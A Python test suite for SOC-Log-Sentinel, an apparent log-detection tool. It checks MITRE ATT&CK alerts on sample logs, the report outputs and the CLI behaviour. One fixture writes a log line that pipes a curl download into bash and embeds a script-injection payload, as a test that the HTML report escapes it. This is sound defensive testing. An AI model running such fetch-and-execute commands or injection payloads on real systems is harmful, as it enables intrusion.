"""Unit and integration tests for SOC-Log-Sentinel."""

from __future__ import annotations

import json
from pathlib import Path

from soc_sentinel.cli import main
from soc_sentinel.detector import analyze_path
from soc_sentinel.reporters import format_html, format_json, format_markdown

EXAMPLES_DIR = Path(__file__).resolve().parent.parent / "examples"


def test_syslog_detects_brute_force_compromise_privesc_and_exec() -> None:
    report = analyze_path(EXAMPLES_DIR / "auth_sample.log", brute_force_threshold=5)
    assert report.total_events == 9
    mitre_ids = {a.mitre.technique_id for a in report.alerts}
    assert "T1110" in mitre_ids  # Brute Force
    assert "T1078" in mitre_ids  # Valid Accounts (success after brute force)
    assert "T1548" in mitre_ids  # Privilege Escalation (sudo root)
    assert "T1053" in mitre_ids  # Scheduled Task/Job (crontab)
    assert "T1059" in mitre_ids  # Command & Scripting Interpreter (curl | bash)
    assert report.risk_level == "CRITICAL"


def test_windows_json_detects_4625_4698_and_encoded_powershell() -> None:
    report = analyze_path(EXAMPLES_DIR / "windows_events.json", brute_force_threshold=5)
    assert report.total_events == 7
    mitre_ids = {a.mitre.technique_id for a in report.alerts}
    assert "T1110" in mitre_ids
    assert "T1053" in mitre_ids
    assert "T1059" in mitre_ids
    for alert in report.alerts:
        assert len(alert.containment_steps) >= 2


def test_windows_csv_detects_admin_group_service_and_shadow_deletion() -> None:
    report = analyze_path(EXAMPLES_DIR / "windows_events.csv")
    assert report.total_events == 3
    mitre_ids = {a.mitre.technique_id for a in report.alerts}
    assert "T1098" in mitre_ids      # Account Manipulation (4732)
    assert "T1543.003" in mitre_ids  # Windows Service (7045)
    assert "T1490" in mitre_ids      # Inhibit System Recovery (vssadmin)


def test_clean_log_produces_zero_alerts(tmp_path: Path) -> None:
    clean_log = tmp_path / "clean.log"
    clean_log.write_text(
        "Dec  7 03:00:01 app-01 systemd[1]: Started Daily apt download activities.\n"
        "Dec  7 03:00:05 app-01 sshd[500]: Accepted publickey for ops from 198.51.100.5 port 51200 ssh2\n",
        encoding="utf-8",
    )
    report = analyze_path(clean_log)
    assert report.total_events == 2
    assert len(report.alerts) == 0
    assert report.risk_level == "CLEAN"
    assert report.risk_score == 0


def test_html_report_escapes_malicious_log_payload(tmp_path: Path) -> None:
    xss_log = tmp_path / "xss.log"
    xss_log.write_text(
        "Dec  7 03:10:01 host-1 bash[99]: curl http://198.51.100.1/<script>alert(1)</script> | bash\n",
        encoding="utf-8",
    )
    report = analyze_path(xss_log)
    html_out = format_html(report)
    assert "<script>alert(1)</script>" not in html_out
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in html_out


def test_cli_outputs_json_markdown_and_html(tmp_path: Path) -> None:
    out_dir = tmp_path / "soc_reports"
    code = main(["analyze", str(EXAMPLES_DIR), "--format", "all", "--output-dir", str(out_dir)])
    assert code == 0

    json_path = out_dir / "soc_report.json"
    md_path = out_dir / "soc_report.md"
    html_path = out_dir / "soc_report.html"
    assert json_path.exists()
    assert md_path.exists()
    assert html_path.exists()

    data = json.loads(json_path.read_text(encoding="utf-8"))
    assert data["tool"] == "SOC-Log-Sentinel"
    assert data["total_alerts"] >= 8
    assert "MITRE ATT&CK" in md_path.read_text(encoding="utf-8")


def test_cli_fail_on_and_missing_target() -> None:
    assert main(["analyze", str(EXAMPLES_DIR), "--fail-on", "CRITICAL"]) == 1
    assert main(["analyze", str(EXAMPLES_DIR / "nonexistent.log")]) == 2
